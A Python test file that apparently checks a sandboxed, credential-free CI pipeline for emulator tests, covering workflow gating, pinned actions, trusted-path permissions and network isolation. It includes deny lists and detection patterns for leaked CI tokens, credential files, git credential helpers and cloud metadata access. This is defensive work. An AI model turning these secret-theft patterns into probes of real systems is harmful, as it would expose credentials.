"""Revisions 23-24 (owner decision N2 = option C): credential-free emulator CI. Static workflow checks and adversarial
tests of every trusted component. No network, no GitHub."""
import ast, base64, contextlib, errno, hashlib, io, json, os, re, shutil, socket, stat, subprocess, sys, tempfile, unittest, zipfile
from unittest import mock
import yaml
HERE = os.path.dirname(os.path.abspath(__file__)); CI = os.path.join(HERE, "..", "ci"); WF = os.path.join(HERE, "..", "workflows", "ci-tests")
sys.path.insert(0, CI); sys.path.insert(0, os.path.join(HERE, "..", "inspect"))
import ci_isolation_check as IC, ci_targets as CT, emulator_runner as ER, lockfile_review as LR
import trusted_path as TP, exec_trust as XT, sandbox_fs as SF, fetch_binaries as FB, evidence_collect as EC, evidence_publish as EP, cleanup_verify as CV

FILES = ("emulator-deps-prepare.yml", "emulator-tests.yml")
GATE = ("${{ github.repository_id == 1447799420 && github.ref == 'refs/heads/main' && github.event_name == 'workflow_dispatch' "
        "&& github.triggering_actor == 'drknss89' && vars.DARTS_EMULATOR_CI == 'enabled' }}")
WRAP = re.compile(r"^/usr/bin/sudo /usr/bin/bash /usr/lib/darts-ci/ci_run\.sh (online|offline) ([a-z0-9-]+) (\d+) (--show isolation )?-- /usr/bin/python3 -I -S /usr/lib/darts-ci/")
PINS = {"actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1", "actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9"}
def load(n): return yaml.safe_load(open(os.path.join(WF, n)))
def text(n): return "\n".join(l for l in open(os.path.join(WF, n)).read().splitlines() if not l.lstrip().startswith("#"))
def steps(n): (j,) = load(n)["jobs"].values(); return j["steps"]
def quiet(f, *a, **k):
    o = io.StringIO()
    with contextlib.redirect_stdout(o): r = f(*a, **k)
    return r, o.getvalue()
def sri(seed): return "sha512-" + base64.b64encode(hashlib.sha512(seed.encode()).digest()).decode()

class Workflows(unittest.TestCase):
    def test_triggers_permissions_no_credentials(self):
        for n in FILES:
            w, t = load(n), text(n)
            self.assertEqual(w[True], {"workflow_dispatch": {}}, n); self.assertEqual(w["permissions"], {})
            (j,) = w["jobs"].values()
            self.assertEqual(j["permissions"], {"contents": "read"}); self.assertEqual(j["if"], GATE); self.assertNotIn("environment", j)
            for bad in ("id-token", "secrets.", "google-github-actions", "pull_request", "self-hosted", "GITHUB_TOKEN", "github.token", "inputs."):
                self.assertNotIn(bad, t, "%s: %s" % (n, bad))
            self.assertEqual(set(re.findall(r"vars\.(\w+)", t)), {"DARTS_EMULATOR_CI"})
    def test_pins_and_checkouts(self):
        for n in FILES:
            for s in steps(n):
                if "uses" in s:
                    self.assertIn(s["uses"], PINS)
                    if "checkout" in s["uses"]: self.assertIs(s["with"]["persist-credentials"], False); self.assertNotIn("token", s["with"])
    def test_all_sandbox_commands_go_through_ci_run(self):
        tp = re.compile(r"(^|\s)(npm|npx|node|pip|playwright)\b|emulator_runner\.py|fetch_binaries\.py|ci_isolation_check\.py|evidence_collect\.py")
        for n in FILES:
            for s in steps(n):
                r = s.get("run", "")
                for line in [l for l in r.splitlines() if l.strip()]:
                    if tp.search(line): self.assertTrue(WRAP.match(line), "%s: %s" % (n, line))
                self.assertNotIn("sudo -u", r); self.assertNotIn("runuser", r)
    def test_offline_for_package_code_and_order(self):
        for n in FILES:
            st = steps(n); runs = [s.get("run", "") for s in st]
            idx = lambda frag: next(i for i, r in enumerate(runs) if frag in r)
            sb, ion = idx("ci_sandbox.sh"), idx("ci_run.sh online iso-online")
            self.assertLess(sb, ion)
            for i, r in enumerate(runs):
                if "emulator_runner.py discover" in r or "emulator_runner.py tests" in r or "evidence_collect.py" in r:
                    self.assertIn("ci_run.sh offline ", r, r)     # offline = isolation pre-check in the same namespace
                if " deps " in r or " locks " in r or "fetch_binaries.py" in r:
                    self.assertIn("ci_run.sh online ", r); self.assertGreater(i, ion)
                if "--show isolation" in r: self.assertIn("ci_run.sh online iso-online", r)
        rt = [s.get("run", "") for s in steps("emulator-tests.yml")]
        self.assertLess(next(i for i, r in enumerate(rt) if "fetch_binaries.py install" in r), next(i for i, r in enumerate(rt) if "emulator_runner.py tests" in r))
        self.assertTrue(any("--upstream /home/darts-test/w/i4/.github/rules-tests" in r for r in rt))
    def test_time_limits(self):
        for n in FILES:
            for s in steps(n):
                m = WRAP.match(s.get("run", ""))
                if m:
                    self.assertIn("timeout-minutes", s, s["name"])
                    self.assertLess(int(m.group(3)) + 60, s["timeout-minutes"] * 60, "wrapper limit + kill grace below the step limit: " + s["name"])
    def test_no_raw_output_and_token_steps_last(self):
        for n in FILES:
            st = steps(n); runs = [s.get("run", "") for s in st]
            for r in runs:
                for line in r.splitlines():
                    if "/var/lib/darts-ci/" in line:
                        self.assertRegex(line.strip(), r'^/usr/bin/sudo /usr/bin/cat /var/lib/darts-ci/collect\.out > "\$RUNNER_TEMP/bundle\.json"$')
                self.assertNotRegex(r, r"\b(tail|head|less|more)\b"); self.assertNotIn("cat /home", r)
            ids = [s.get("id") for s in st]
            c, cl, ev = ids.index("collect"), ids.index("clean"), ids.index("ev")
            up = [i for i, s in enumerate(st) if "upload-artifact" in s.get("uses", "")]
            self.assertEqual(len(up), 1); self.assertTrue(c < cl < ev < up[0])
            self.assertEqual(st[cl]["if"], "${{ always() && steps.sandbox.outcome == 'success' }}"); self.assertIn("cleanup_verify.py", st[cl]["run"])
            self.assertEqual(st[ev]["if"], "${{ always() && !cancelled() && steps.collect.outcome == 'success' && steps.clean.outcome == 'success' }}")
            self.assertEqual(st[up[0]]["if"], "${{ always() && !cancelled() && steps.clean.outcome == 'success' && steps.ev.outcome == 'success' && (steps.ev.outputs.class == 'pass' || steps.ev.outputs.class == 'diagnostic') }}")
            self.assertIn("${{ steps.ev.outputs.class }}", st[up[0]]["with"]["name"], "artifact name states PASS or DIAGNOSTIC")
            kind = "tests" if n == "emulator-tests.yml" else "prepare"
            self.assertIn("--status-json \"$RUNNER_TEMP/run-status.json\" --steps " + ",".join(EP.WORKLOAD_STEPS[kind]), st[cl]["run"])
            self.assertIn('--run-status "$RUNNER_TEMP/run-status.json" --class-out "$GITHUB_OUTPUT"', st[ev]["run"])
            names = [m.group(2) for m in (WRAP.match(x.get("run", "")) for x in st) if m]
            self.assertEqual([x for x in names if x not in ("iso-online", "collect")], EP.WORKLOAD_STEPS[kind], "every workload step is in the run status")
            self.assertEqual(st[up[0]]["with"]["retention-days"], 14)
            for s in st[cl:]: self.assertNotIn("ci_run.sh", s.get("run", ""), "no sandbox command after cleanup verification")
    def test_ci_run_static(self):
        s = open(os.path.join(CI, "ci_run.sh")).read()
        self.assertEqual(subprocess.run(["bash", "-n", os.path.join(CI, "ci_run.sh")]).returncode, 0)
        for need in ('"${PY[@]}" "$T/trusted_path.py" "$T" >/dev/null || {', "export PATH=/usr/sbin:/usr/bin LC_ALL=C", "T=/usr/lib/darts-ci; PY=(/usr/bin/python3 -I -S)",
                     '"$T/trusted_path.py" --ancestors-only /var/lib/darts-ci', '"$T/exec_trust.py" --verify /var/lib/darts-ci/exec-closure.json',
                     "DROP=(/usr/bin/setpriv --reuid=darts-test --regid=darts-test --clear-groups --no-new-privs --inh-caps=-all --bounding-set=-all",
                     "/usr/bin/env -i HOME=/home/darts-test", '/usr/bin/unshare "${NETNS[@]}" --mount --fork --kill-child', "NETNS=(); [ \"$MODE\" = offline ] && NETNS=(--net)",
                     "mount --make-rprivate /", '"$T/sandbox_fs.py" "$MODE" /home/darts-test "$ONS" >&4 2>&4 || exit 97',
                     "netns_lo_up.py", '</dev/null >"$OUT" 2>&1 4>"$PRE" &', "exec 4>&-", "::stop-commands::", 'OUT="$S/$NAME.out"',
                     "PGREP=/usr/bin/pgrep; PKILL=/usr/bin/pkill", '. "$T/ci_lib.sh"', 'cleanup_marker "$MARK"; local c=$?',
                     "sandbox process state NOT VERIFIED (pgrep failed); not starting", "CLEANUP NOT VERIFIED (process detection failed)",
                     # revision 25: pre-check in the SAME namespace, immediately before exec of the workload
                     '"$T/ci_isolation_check.py" --config "$T/isolation.json" "${OFF[@]}" >&4 2>&4 || exit 97\n  exec 4>&-\n  exec "${drop[@]}" "$@"',
                     "timeout --signal=TERM --kill-after=20", "finish 3' INT TERM HUP", 'wait "$CH" || rc=$?', ': > "$S/$NAME.started"',
                     "sandbox processes alive before start", "umask 077"):
            self.assertIn(need, s, need)
        self.assertNotRegex(s, r'cat "\$(OUT|PRE)"|tail .*\$OUT')
        self.assertEqual(len(re.findall(r'grep -E "\$VOCAB" "\$(OUT|PRE)"', s)), 2)
        self.assertNotIn("/opt", s); self.assertNotIn("mount -t tmpfs", s, "C1.1: tmpfs mounts are made by sandbox_fs.py")
        self.assertNotIn(': > "$MARK"', s, "the clean marker is written only by ci_lib.sh cleanup_marker")
        code = re.sub(r'"[^"\n]*"', '""', "\n".join(l for l in s.splitlines() if not l.lstrip().startswith("#")))
        self.assertNotRegex(code, r"(^|[^A-Z/])(pgrep|pkill) ", "no direct process calls: only the three-way ci_lib.sh primitives")

class Targets(unittest.TestCase):
    def tree(self, t, locks=True):
        d = tempfile.mkdtemp(); os.makedirs(os.path.join(d, ".github", "ci-tests", "r0"))
        json.dump(t, open(os.path.join(d, ".github", "ci-tests", "targets.json"), "w"))
        if locks:
            for rel in ("r0/package-lock.json", "requirements.txt"): open(os.path.join(d, ".github", "ci-tests", rel), "w").close()
        return d
    def base(self): return json.load(open(os.path.join(HERE, "..", "ci-tests", "targets.json")))
    def test_prepare_and_refusals(self):
        t = self.base(); self.assertEqual(CT.targets("prepare", self.tree(t, False))["r0"], ER_R0)
        with self.assertRaises(SystemExit): CT.targets("tests", self.tree(t))               # binaries null: no trust on first use
        t["i4_test_sha"] = "a" * 40
        with self.assertRaises(SystemExit): CT.targets("tests", self.tree(t))
        t["binaries"] = [{"name": "c", "sha256": "b" * 64, "provenance": {"type": "none", "risk_acceptance": None}}]
        with self.assertRaises(SystemExit): CT.targets("tests", self.tree(t))               # no recorded owner risk acceptance
        t["binaries"][0]["provenance"]["risk_acceptance"] = "issue-10#7523748811"; self.assertEqual(CT.targets("tests", self.tree(t))["i4"], "a" * 40)
        t["binaries"][0]["provenance"] = {"type": "upstream-package", "package": "firebase-tools@15.37.0", "field": "database.expectedChecksumSHA256"}
        self.assertEqual(CT.targets("tests", self.tree(t))["i4"], "a" * 40)
        with self.assertRaises(SystemExit): CT.targets("tests", self.tree(t, locks=False))
        for mut in ({"extra": 1}, {"r0_sha": "e034d14"}, {"playwright": "^1.59.0"}, {"binaries": [{"sha256": None}]}):
            with self.assertRaises(SystemExit, msg=str(mut)): CT.targets("tests", self.tree(dict(t, **mut)))
ER_R0 = "e034d14d018d59546967451f1174e14528f357d8"

class Isolation(unittest.TestCase):
    def rows(self, f, *a, **k):
        r = IC.R()
        with contextlib.redirect_stdout(io.StringIO()): f(r, *a, **k)
        return [s for s, _ in r.rows]
    def test_online_checks(self):
        self.assertEqual(self.rows(IC.check_env, {"HOME": "/h", "PATH": "/b", "LANG": "C", "JAVA_HOME": "/j"}), ["PASS"])
        for k in ("GITHUB_TOKEN", "ACTIONS_RUNTIME_TOKEN", "ACTIONS_ID_TOKEN_REQUEST_TOKEN", "RUNNER_TEMP", "GOOGLE_APPLICATION_CREDENTIALS"):
            self.assertEqual(self.rows(IC.check_env, {"HOME": "/h", k: "v"}), ["FAIL"], k)
        self.assertEqual(self.rows(IC.check_identity, 1001, 1002, {"darts-test"}, 1), ["PASS"] * 3)
        for args in ((1001, 0, {"x"}, 1), (1001, 1001, {"x"}, 1), (1001, 1002, {"docker"}, 1), (1001, 1002, {"x"}, 0)):
            self.assertIn("FAIL", self.rows(IC.check_identity, *args))
        d = tempfile.mkdtemp()
        self.assertEqual(self.rows(IC.check_denied, [d]), ["FAIL"])
        with mock.patch("os.stat", side_effect=PermissionError): self.assertEqual(self.rows(IC.check_denied, [d]), ["PASS"])
        self.assertEqual(self.rows(IC.check_denied, [d + "/missing"]), ["UNVERIFIED"]); self.assertEqual(self.rows(IC.check_denied, []), ["UNVERIFIED"])
        self.assertEqual(self.rows(IC.check_sinkhole, resolve=lambda h: {"0.0.0.0", "::"}), ["PASS"])
        self.assertEqual(self.rows(IC.check_sinkhole, resolve=lambda h: {"142.250.1.1"}), ["FAIL"])
        def refused(ip, port): raise ConnectionRefusedError()
        self.assertEqual(self.rows(IC.check_metadata, connect=refused), ["PASS", "PASS"])
        self.assertEqual(self.rows(IC.check_metadata, connect=lambda ip, port: None), ["FAIL", "FAIL"])
    def test_trees_and_files(self):
        h = tempfile.mkdtemp(); open(os.path.join(h, ".npmrc"), "w").close(); self.assertEqual(self.rows(IC.check_cred_files, h), ["FAIL"])
        t = tempfile.mkdtemp(); os.makedirs(os.path.join(t, "a", ".git")); cfg = os.path.join(t, "a", ".git", "config")
        open(cfg, "w").write('[remote "origin"]\n\turl = https://github.com/drknss89/darts-scorer\n'); self.assertEqual(self.rows(IC.check_trees, [t]), ["PASS"])
        for bad in ('[http]\n\textraheader = AUTHORIZATION: basic x\n', "[credential]\n\thelper = store\n", "url = https://x:abc@github.com/a\n"):
            open(cfg, "w").write(bad); self.assertEqual(self.rows(IC.check_trees, [t]), ["FAIL"])
    def test_trusted_not_writable(self):
        d = tempfile.mkdtemp(); open(os.path.join(d, "x.py"), "w").close()
        self.assertEqual(self.rows(IC.check_trusted, d, access=lambda p, m: False), ["PASS"])
        self.assertEqual(self.rows(IC.check_trusted, d, access=lambda p, m: p.endswith("x.py")), ["FAIL"])
        self.assertEqual(self.rows(IC.check_trusted, d, access=lambda p, m: p == "/"), ["FAIL"], "an ancestor writable is a failure")
        self.assertEqual(self.rows(IC.check_trusted, d + "/none"), ["UNVERIFIED"])
    def test_offline_checks_positive(self):
        def refuse(ip, port): raise OSError(101, "Network is unreachable")
        def nodns(h): raise socket.gaierror(-3, "Temporary failure in name resolution")
        self.assertEqual(self.rows(IC.check_offline, ifaddrs={"lo": True}, tcp=refuse, udp=refuse, resolve=nodns, exists=lambda p: False), ["PASS"] * 4)
    def test_offline_checks_negative(self):
        def refuse(ip, port): raise OSError(101, "Network is unreachable")
        def nodns(h): raise socket.gaierror(-3, "Temporary failure in name resolution")
        ok = dict(ifaddrs={"lo": True}, tcp=refuse, udp=refuse, resolve=nodns, exists=lambda p: False)
        cases = {"second interface": dict(ifaddrs={"lo": True, "eth0": True}),
                 "direct IPv4 TCP": dict(tcp=lambda ip, port: None if "." in ip else refuse(ip, port)),
                 "direct IPv6 TCP": dict(tcp=lambda ip, port: None if ":" in ip else refuse(ip, port)),
                 "UDP (e.g. DNS to 8.8.8.8)": dict(udp=lambda ip, port: None if port == 53 else refuse(ip, port)),
                 "DNS resolves": dict(resolve=lambda h: [("x",)]),
                 "D-Bus socket": dict(exists=lambda p: p == "/run/dbus/system_bus_socket"),
                 "resolved varlink": dict(exists=lambda p: "io.systemd.Resolve" in p)}
        for why, mut in cases.items():
            self.assertIn("FAIL", self.rows(IC.check_offline, **dict(ok, **mut)), why)
    def test_config(self):
        p = os.path.join(tempfile.mkdtemp(), "iso.json"); json.dump({"runner_uid": 1001, "deny": ["/x"], "trees": ["/y"]}, open(p, "w"))
        with mock.patch.object(IC, "check_env"), mock.patch.object(IC, "check_identity") as ci, mock.patch.object(IC, "check_processes"), \
             mock.patch.object(IC, "check_denied") as cd, mock.patch.object(IC, "check_docker"), mock.patch.object(IC, "check_cred_files"), \
             mock.patch.object(IC, "check_trees") as ct, mock.patch.object(IC, "check_trusted"), mock.patch.object(IC, "check_offline") as co:
            quiet(IC.main, ["--config", p, "--offline"])
            self.assertEqual(ci.call_args[0][1], 1001); self.assertEqual(cd.call_args[0][1], ["/x"]); self.assertEqual(ct.call_args[0][1], ["/y"]); self.assertTrue(co.called)
        for bad in ("{", json.dumps({"deny": []}), json.dumps({"runner_uid": "x", "deny": [], "trees": []})):
            open(p, "w").write(bad); self.assertEqual(quiet(IC.main, ["--config", p])[0], 2, bad)
        self.assertEqual(quiet(IC.main, [])[0], 2)
    def test_inconclusive_is_unverified(self):
        import errno as E
        rows = self.rows
        self.assertIn("UNVERIFIED", rows(IC.check_identity, 1001, 1002, {"x"}, 2), "sudo exit 2"); self.assertIn("UNVERIFIED", rows(IC.check_identity, 1001, 1002, {"x"}, "error"))
        with mock.patch.object(IC.grp, "getgrgid", side_effect=KeyError(5)), mock.patch.object(IC.os, "getgroups", return_value=[5]):
            self.assertIn("UNVERIFIED", rows(IC.check_identity, 1001, 1002, None, 1), "unresolvable group")
        d = tempfile.mkdtemp(); os.makedirs(os.path.join(d, "1"))
        st = lambda p: mock.Mock(st_uid=0)
        def eio(p, m="r"): raise OSError(E.EIO, "io")
        self.assertEqual(rows(IC.check_processes, d, 1002, st, eio), ["UNVERIFIED"], "unexpected errno reading another process")
        def deny(p, m="r"): raise PermissionError(E.EACCES, "denied")
        self.assertEqual(rows(IC.check_processes, d, 1002, st, deny), ["PASS"])
        def st_err(p): raise OSError(E.EIO, "io")
        os.makedirs(os.path.join(d, "2"))
        self.assertEqual(rows(IC.check_processes, d, 1002, lambda p: st(p) if p.endswith("1") else st_err(p), deny), ["UNVERIFIED"], "incomplete enumeration")
        with mock.patch.object(IC, "exists_strict", return_value=None): self.assertEqual(rows(IC.check_docker), ["UNVERIFIED"])
        def lst_eacces(p): raise PermissionError(E.EACCES, "denied")
        self.assertEqual(rows(IC.check_cred_files, tempfile.mkdtemp(), lst_eacces), ["UNVERIFIED"], "state of credential files unknown")
        def walk_err(t, onerror=None):
            onerror(OSError(E.EACCES, "denied")); yield (t, [], [])
        self.assertEqual(rows(IC.check_trees, ["/x"], walk_err), ["UNVERIFIED"], "incomplete tree enumeration")
        t = tempfile.mkdtemp(); os.makedirs(os.path.join(t, "a", ".git")); open(os.path.join(t, "a", ".git", "config"), "w").write("[core]\n")
        with mock.patch("builtins.open", side_effect=OSError(E.EIO, "io")): self.assertEqual(rows(IC.check_trees, [t]), ["UNVERIFIED"])
        def gaierr(h): raise OSError(E.EIO, "x")
        self.assertEqual(rows(IC.check_sinkhole, resolve=gaierr), ["UNVERIFIED"]); self.assertEqual(rows(IC.check_sinkhole, resolve=lambda h: set()), ["FAIL"])
        def timeout(ip, port): raise socket.timeout("t")
        def enetunreach(ip, port): raise OSError(E.ENETUNREACH, "u")
        def eio2(ip, port): raise OSError(E.EIO, "io")
        self.assertEqual(rows(IC.check_metadata, connect=timeout), ["UNVERIFIED", "UNVERIFIED"], "a timeout is inconclusive")
        self.assertEqual(rows(IC.check_metadata, connect=enetunreach), ["PASS", "PASS"]); self.assertEqual(rows(IC.check_metadata, connect=eio2), ["UNVERIFIED", "UNVERIFIED"])
        def nodns(h): raise socket.gaierror(-3, "temporary failure")
        ok = dict(ifaddrs={"lo": True}, tcp=enetunreach, udp=enetunreach, resolve=nodns, exists=lambda p: False)
        self.assertEqual(rows(IC.check_offline, **ok), ["PASS"] * 4)
        for why, mut in {"tcp timeout": dict(tcp=timeout), "udp EIO": dict(udp=eio2), "dns OSError not gaierror": dict(resolve=gaierr),
                         "dns empty answer": dict(resolve=lambda h: []), "socket state unknown": dict(exists=lambda p: None)}.items():
            self.assertIn("UNVERIFIED", rows(IC.check_offline, **dict(ok, **mut)), why); self.assertNotIn("FAIL", rows(IC.check_offline, **dict(ok, **mut)), why)
        with mock.patch.object(IC.socket, "if_nameindex", side_effect=OSError(E.EIO, "io")):
            self.assertIn("UNVERIFIED", rows(IC.check_offline, tcp=enetunreach, udp=enetunreach, resolve=nodns, exists=lambda p: False))
        self.assertEqual(rows(IC.check_offline, **dict(ok, ifaddrs={})), ["FAIL", "PASS", "PASS", "PASS"], "no loopback at all is wrong")
        def noipv6(ip, port):
            if ":" in ip: raise OSError(E.EAFNOSUPPORT, "Address family not supported")
            raise OSError(E.ENETUNREACH, "u")
        self.assertEqual(rows(IC.check_offline, **dict(ok, tcp=noipv6, udp=noipv6)), ["PASS"] * 4, "no IPv6 stack = cannot reach (expected)")
        td = tempfile.mkdtemp(); open(os.path.join(td, "x"), "w").close()
        def twalk(t, onerror=None):
            onerror(OSError(E.EACCES, "x")); yield (t, [], ["x"])
        self.assertEqual(rows(IC.check_trusted, td, access=lambda p, m: False, walk=twalk), ["UNVERIFIED"])
        self.assertEqual(rows(IC.check_trusted, tempfile.mkdtemp(), access=lambda p, m: False), ["UNVERIFIED"], "empty tool directory")
    def test_guarded_and_completeness(self):
        r = IC.R()
        def boom(r): raise RuntimeError("x")
        boom.__name__ = "check_docker"
        with contextlib.redirect_stdout(io.StringIO()): IC.guarded(r, boom)
        self.assertEqual(r.rows, [("UNVERIFIED", "I5 check raised RuntimeError")])
        p = os.path.join(tempfile.mkdtemp(), "iso.json"); json.dump({"runner_uid": 1001, "deny": ["/x"], "trees": ["/y"]}, open(p, "w"))
        names = ["check_env", "check_identity", "check_processes", "check_denied", "check_docker", "check_cred_files", "check_trees", "check_trusted", "check_offline"]
        patches = [mock.patch.object(IC, n, lambda r, *a, _n=n: r.add("PASS", IC.CHECK_LABELS[_n] + " ok")) for n in names]
        for x in patches: x.start()
        try:
            rc, out = quiet(IC.main, ["--config", p, "--offline"])
            self.assertEqual(rc, 2, "I11-I13 never reported, so the result is UNVERIFIED"); self.assertIn("I0 not every check reported", out)
        finally:
            for x in patches: x.stop()
    def test_sandbox_script(self):
        s = open(os.path.join(CI, "ci_sandbox.sh")).read()
        self.assertEqual(subprocess.run(["bash", "-n", os.path.join(CI, "ci_sandbox.sh")]).returncode, 0)
        self.assertNotIn("rm -", s); self.assertIn('install -d -o root -g root -m 0755 "$T"', s); self.assertIn("T=/usr/lib/darts-ci; PY=(/usr/bin/python3 -I -S)", s)
        self.assertIn("install -d -o root -g root -m 0700 /var/lib/darts-ci", s); self.assertIn('"${PY[@]}" "$T/trusted_path.py" "$T"', s)
        self.assertNotIn('"$DEST/trusted"', s); self.assertIn('chmod 0750 "$RH"', s); self.assertNotIn("/opt", s.split("set -euo pipefail", 1)[1])
        self.assertIn('open("/usr/lib/darts-ci/isolation.json", "x")', s); self.assertIn('chmod 0644 "$T/isolation.json"', s)
        self.assertLess(s.index('open("/usr/lib/darts-ci/isolation.json"'), s.index('"${PY[@]}" "$T/trusted_path.py" "$T"'), "parameters are covered by the trusted-path check")
        # C1.1 P2/P3/P5: fixed PATH first; the read-only preflight precedes EVERY system change; closure recorded root-only
        body = s.split("set -euo pipefail\n", 1)[1]
        self.assertTrue(body.startswith("export PATH=/usr/sbin:/usr/bin LC_ALL=C\n"), "fixed PATH is the first command")
        pre = s.index('"$TCI/.github/ci/trusted_path.py" --ancestors-only /usr/lib /var/lib /usr/bin /usr/sbin')
        self.assertLess(s.index('"$TCI/.github/ci/exec_trust.py" --check'), s.index("useradd"))
        for change in ("useradd", 'chmod 0750 "$RH"', ">> /etc/hosts", "iptables -I", 'install -d -o root -g root -m 0755 "$T"', "install -d -o root -g root -m 0700 /var/lib/darts-ci"):
            self.assertLess(pre, s.index(change), change)
        self.assertLess(s.index("install -d -o root -g root -m 0700 /var/lib/darts-ci"), s.index('"$T/exec_trust.py" --record /var/lib/darts-ci/exec-closure.json'))
        self.assertIn('echo "sandbox setup stopped at stage $STAGE/8 (exit $rc)"', s); self.assertEqual(sorted(set(re.findall(r"^STAGE=([1-8])\b", s, re.M))), [str(i) for i in range(1, 9)])

class TrustedPath(unittest.TestCase):
    def fake(self, entries):
        """entries: path -> (mode, uid, nlink)"""
        def lstat(p):
            if p not in entries: raise FileNotFoundError(p)
            m, u, n = entries[p]; return mock.Mock(st_mode=m, st_uid=u, st_nlink=n)
        def walk(root, onerror=None):
            kids = sorted(p for p in entries if os.path.dirname(p) == root and p != root)
            yield root, [os.path.basename(k) for k in kids if stat.S_ISDIR(entries[k][0])], [os.path.basename(k) for k in kids if not stat.S_ISDIR(entries[k][0])]
        return lstat, walk
    def good(self):
        D, F = stat.S_IFDIR | 0o755, stat.S_IFREG | 0o644
        return {"/": (D, 0, 2), "/usr": (D, 0, 2), "/usr/lib": (D, 0, 2), "/usr/lib/darts-ci": (D, 0, 2), "/usr/lib/darts-ci/a.py": (F, 0, 1), "/usr/lib/darts-ci/targets.json": (F, 0, 1)}
    def test_good(self):
        l, w = self.fake(self.good()); self.assertEqual(TP.problems("/usr/lib/darts-ci", l, w), [])
    def test_hosted_opt_reproduced(self):
        """C1.1: the hosted image's /opt (0777, observed in run 48165005558) fails exactly as on the runner; sticky or
        group-writable ancestors fail too (no exception was added); --ancestors-only applies the same rules."""
        D, F = stat.S_IFDIR | 0o755, stat.S_IFREG | 0o644
        e = {"/": (D, 0, 2), "/opt": (stat.S_IFDIR | 0o777, 0, 2), "/opt/darts-ci": (D, 0, 2), "/opt/darts-ci/a.py": (F, 0, 1)}
        l, w = self.fake(e); f, u = TP.check("/opt/darts-ci", l, w)
        self.assertEqual(f, ["ancestor /opt writable by group/others"]); self.assertEqual(u, [])
        for mode in (0o1777, 0o775, 0o757):
            e["/opt"] = (stat.S_IFDIR | mode, 0, 2); l, w = self.fake(e)
            self.assertEqual(TP.ancestors("/opt/darts-ci", l)[0], ["ancestor /opt writable by group/others"], oct(mode))
        l, w = self.fake(self.good()); self.assertEqual(TP.ancestors("/usr/lib", l), ([], []))
        e = self.good(); e["/usr"] = (stat.S_IFLNK | 0o777, 0, 1); l, w = self.fake(e)
        self.assertIn("ancestor /usr is a symlink", TP.ancestors("/usr/lib", l)[0])
        walked = []
        def nowalk(*a, **k): walked.append(1); return iter(())
        TP.ancestors("/usr/lib/darts-ci", self.fake(self.good())[0]); self.assertEqual(walked, [], "--ancestors-only never walks")
        r = subprocess.run([sys.executable, "-I", "-S", os.path.join(CI, "trusted_path.py"), "--ancestors-only", "/"], capture_output=True, text=True)
        self.assertEqual(r.returncode, 0 if os.stat("/").st_uid == 0 and not os.stat("/").st_mode & 0o022 else 1)
        r = subprocess.run([sys.executable, "-I", "-S", os.path.join(CI, "trusted_path.py"), "--ancestors-only"], capture_output=True, text=True); self.assertEqual(r.returncode, 2)
    def test_bad(self):
        cases = {"file not root": ("/usr/lib/darts-ci/a.py", (stat.S_IFREG | 0o644, 1001, 1)),
                 "group writable file": ("/usr/lib/darts-ci/a.py", (stat.S_IFREG | 0o664, 0, 1)),
                 "symlinked file": ("/usr/lib/darts-ci/a.py", (stat.S_IFLNK | 0o777, 0, 1)),
                 "hard-linked file": ("/usr/lib/darts-ci/a.py", (stat.S_IFREG | 0o644, 0, 2)),
                 "fifo": ("/usr/lib/darts-ci/a.py", (stat.S_IFIFO | 0o644, 0, 1)),
                 "ancestor writable (like /tmp)": ("/usr/lib", (stat.S_IFDIR | 0o1777, 0, 2)),
                 "ancestor 0777 (like hosted /opt)": ("/usr/lib", (stat.S_IFDIR | 0o777, 0, 2)),
                 "ancestor owned by user": ("/usr/lib", (stat.S_IFDIR | 0o755, 1001, 2)),
                 "ancestor symlink": ("/usr", (stat.S_IFLNK | 0o777, 0, 1)),
                 "tool dir world-writable": ("/usr/lib/darts-ci", (stat.S_IFDIR | 0o757, 0, 2))}
        for why, (p, v) in cases.items():
            e = self.good(); e[p] = v; l, w = self.fake(e); self.assertTrue(TP.problems("/usr/lib/darts-ci", l, w), why)

C1_MAP = {".github/workflows/emulator-deps-prepare.yml": "workflows/ci-tests/emulator-deps-prepare.yml",
          ".github/workflows/emulator-tests.yml": "workflows/ci-tests/emulator-tests.yml", ".github/ci-tests/targets.json": "ci-tests/targets.json",
          ".github/ci/lockfile_review.py": "inspect/lockfile_review.py"}
for _f in ("ci_run.sh", "ci_lib.sh", "ci_sandbox.sh", "ci_isolation_check.py", "ci_targets.py", "cleanup_verify.py", "emulator_runner.py", "evidence_collect.py",
           "evidence_publish.py", "fetch_binaries.py", "netns_lo_up.py", "trusted_path.py", "exec_trust.py", "sandbox_fs.py"):
    C1_MAP[".github/ci/" + _f] = "ci/" + _f
class C1Diff(unittest.TestCase):
    """Revision 25: the C1 review diff adds exactly these files, byte-identical to their proposal sources."""
    def test_diff_matches_sources(self):
        d = tempfile.mkdtemp(); subprocess.run(["git", "init", "-q", d], check=True)
        r = subprocess.run(["git", "apply", os.path.join(HERE, "..", "c1", "C1-review.diff")], cwd=d, capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stderr)
        got = sorted(os.path.relpath(os.path.join(b, f), d) for b, _, fs in os.walk(d) if ".git" not in b.split(os.sep) for f in fs)
        self.assertEqual(got, sorted(C1_MAP))
        for dst, src in C1_MAP.items():
            self.assertEqual(open(os.path.join(d, dst), "rb").read(), open(os.path.join(HERE, "..", src), "rb").read(), dst)
    def test_no_permission_or_trigger_expansion(self):
        t = open(os.path.join(HERE, "..", "c1", "C1-review.diff")).read()
        t = "\n".join(part for part in t.split("diff --git ") if part.startswith("a/.github/workflows/"))   # workflow files only
        self.assertEqual(t.count("+++ b/.github/workflows/"), 2)
        for bad in ("id-token", "pull_request", "push:", "schedule:", "secrets.", "environment:", "contents: write", "actions: write"):
            self.assertNotIn(bad, "\n".join(l for l in t.splitlines() if l.startswith("+") and not l.lstrip("+").lstrip().startswith("#")), bad)

class Manifest(unittest.TestCase):
    def test_blob_shas_current(self):
        t = open(os.path.join(HERE, "..", "REVIEW-MANIFEST-R22-R25.md")).read()
        rows = re.findall(r"^\| `([^`]+)` \| `([0-9a-f]{40})` \| (\d+) \|", t, re.M)
        self.assertGreaterEqual(len(rows), 25)
        for path, blob, n in rows:
            if path == "tests/test_ci_tests.py": continue          # this file changes when the manifest is regenerated
            f = os.path.join(HERE, "..", path)
            got = subprocess.run(["git", "hash-object", f], capture_output=True, text=True).stdout.strip()
            self.assertEqual(got, blob, path); self.assertEqual(sum(1 for _ in open(f, "rb")), int(n), path)

class C11Diff(unittest.TestCase):
